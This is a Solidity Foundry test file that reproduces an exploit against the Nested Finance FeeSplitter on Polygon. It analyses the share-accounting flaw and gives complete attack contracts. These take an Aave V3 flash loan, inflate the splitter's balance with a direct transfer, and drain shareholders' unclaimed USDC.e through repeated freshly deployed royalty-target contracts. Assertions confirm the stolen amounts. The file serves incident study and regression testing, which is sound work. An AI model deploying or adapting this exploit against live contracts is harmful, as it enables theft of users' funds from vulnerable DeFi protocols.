// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 11,871.449356 USDC.e left the FeeSplitter (11,917.264973 -> 45.815617); the attacker made 11,291.830236 USDC.e
// Attacker : https://polygonscan.com/address/0x000000000000e4735758ae082fcdcf4f84317e7c
// Attack Contract : https://polygonscan.com/address/0x0c23fad40ca70ae00105af967da936d2dfc40de7 (created by 0x8cb6d7b79bfd0b244a589079c3b52e1e4bf7c6b6 in the attack tx)
// Vulnerable Contract : https://polygonscan.com/address/0x449d088c9f184af598fe72d26742a58a11c5200f
// Attack Tx : https://polygonscan.com/tx/0xd362a3d5fdd4048d2987d947558ded1685d55d3f5b63671cc579485603605735

// @Info
// Vulnerable Contract Code : https://polygonscan.com/address/0x449d088c9f184af598fe72d26742a58a11c5200f#code (Nested Finance FeeSplitter.getAmountDue, sendFeesWithRoyalties)
// Victim : the same contract (the fees its shareholders had not claimed yet)
// Flash loan : Aave V3 on Polygon, USDC.e, 0.05% premium

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2136151801942712476
//
// FeeSplitter keeps a share count per token and pays each account from the contract's token balance:
//     function getAmountDue(address _account, IERC20 _token) public view returns (uint256) {
//         uint256 totalReceived = _tokenRecords.totalReleased + _token.balanceOf(address(this));
//         return (totalReceived * _tokenRecords.shares[_account]) / _totalShares - _tokenRecords.released[_account];
//     }
// Shares are only added by sendFees / sendFeesWithRoyalties, one share per token unit paid in, and
// sendFeesWithRoyalties(_royaltiesTarget, _token, _amount) can be called by anyone with any _royaltiesTarget, which
// receives _amount * royaltiesWeight / totalWeights shares. Tokens transferred straight to the contract raise
// totalReceived without adding shares, so every share is then worth more than the token unit that bought it.
//
// The attacker flash-borrows USDC.e from Aave V3, transfers 36 x totalShares(USDC.e) to the FeeSplitter, and then
// repeats: deploy a fresh contract, name it the royalties target of a fee of 1.5 x the original totalShares, and have
// it call releaseTokensNoETH. The fresh account's share of the inflated totalReceived is several times the fee, so
// each round takes out more than it puts in; 18 rounds take back the transferred tokens together with the
// 11,871.449356 USDC.e that belonged to the existing shareholders. The loan is repaid with its 0.05% premium.
//
// The multipliers (36, 1.5) and the 10,000 USDC.e added to the loan are read from the attack tx; the amounts are
// computed from the fork state. The PoC stops once the FeeSplitter holds under 1,000 USDC.e, which gives the same 18
// rounds. It runs from a fresh contract, and its profit equals the attacker's net USDC.e in the attack tx to the wei.
//
// Run with --evm-version cancun: the Aave V3 pool reverts under shanghai.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IFeeSplitter {
    function totalShares(address token) external view returns (uint256);
    function sendFeesWithRoyalties(address royaltiesTarget, address token, uint256 amount) external;
    function releaseTokensNoETH(address[] calldata tokens) external;
}

interface IAavePool {
    function flashLoanSimple(
        address receiver,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

contract NestedFinance_exp is BaseTestWithBalanceLog {
    IERC20 constant USDC = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174); // USDC.e
    IFeeSplitter constant SPLITTER = IFeeSplitter(0x449D088C9f184AF598fe72d26742A58A11c5200f);

    NestedFinanceAttacker attackContract;

    function setUp() public {
        vm.createSelectFork("polygon", 99_344_965 - 1);
        attackContract = new NestedFinanceAttacker();
        attacker = address(attackContract);
        fundingToken = address(USDC);
        vm.label(address(USDC), "USDC.e");
        vm.label(address(SPLITTER), "FeeSplitter");
        vm.label(0x794a61358D6845594F94dc1DB02A252b5b4814aD, "Aave V3 Pool");
    }

    function testExploit() public balanceLog {
        uint256 splitterBefore = USDC.balanceOf(address(SPLITTER));
        uint256 before = USDC.balanceOf(address(attackContract));

        attackContract.attack();

        uint256 profit = USDC.balanceOf(address(attackContract)) - before;
        uint256 splitterAfter = USDC.balanceOf(address(SPLITTER));
        emit log_named_uint("rounds", attackContract.rounds());
        emit log_named_decimal_uint("FeeSplitter USDC.e before", splitterBefore, 6);
        emit log_named_decimal_uint("FeeSplitter USDC.e after", splitterAfter, 6);
        emit log_named_decimal_uint("attacker USDC.e profit", profit, 6);
        // Both from the receipt of the attack tx: the net USDC.e out of the FeeSplitter, and the USDC.e the
        // attacker's address received.
        assertEq(splitterBefore - splitterAfter, 11_871_449_356);
        assertEq(profit, 11_291_830_236);
    }
}

contract NestedFinanceAttacker {
    IERC20 constant USDC = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
    IFeeSplitter constant SPLITTER = IFeeSplitter(0x449D088C9f184AF598fe72d26742A58A11c5200f);
    IAavePool constant AAVE = IAavePool(0x794a61358D6845594F94dc1DB02A252b5b4814aD);

    uint256 constant DONATION_MULTIPLE = 36; // direct transfer = 36 x totalShares
    uint256 constant LOAN_EXTRA = 10_000e6; // borrowed on top of the transfer and one fee
    uint256 constant STOP_BELOW = 1000e6; // stop once the FeeSplitter holds less than this

    uint256 public rounds;

    function attack() external {
        uint256 shares = SPLITTER.totalShares(address(USDC));
        uint256 donation = shares * DONATION_MULTIPLE;
        uint256 fee = shares * 15 / 10;
        USDC.approve(address(SPLITTER), type(uint256).max);
        AAVE.flashLoanSimple(address(this), address(USDC), donation + fee + LOAN_EXTRA, abi.encode(donation, fee), 0);
    }

    function executeOperation(
        address,
        uint256 amount,
        uint256 premium,
        address,
        bytes calldata params
    ) external returns (bool) {
        require(msg.sender == address(AAVE), "not Aave");
        (uint256 donation, uint256 fee) = abi.decode(params, (uint256, uint256));

        // 1. Transfer USDC.e straight to the FeeSplitter: totalReceived grows, the share count does not.
        USDC.transfer(address(SPLITTER), donation);

        // 2. Each round a fresh account gets shares for the fee and claims its part of the inflated balance.
        while (USDC.balanceOf(address(SPLITTER)) >= STOP_BELOW) {
            NestedFinanceRoyaltiesTarget target = new NestedFinanceRoyaltiesTarget();
            SPLITTER.sendFeesWithRoyalties(address(target), address(USDC), fee);
            target.claim();
            rounds++;
        }

        // 3. Aave pulls the loan and its premium back.
        USDC.approve(address(AAVE), amount + premium);
        return true;
    }
}

contract NestedFinanceRoyaltiesTarget {
    IERC20 constant USDC = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
    IFeeSplitter constant SPLITTER = IFeeSplitter(0x449D088C9f184AF598fe72d26742A58A11c5200f);

    function claim() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(USDC);
        SPLITTER.releaseTokensNoETH(tokens);
        USDC.transfer(msg.sender, USDC.balanceOf(address(this)));
    }
}
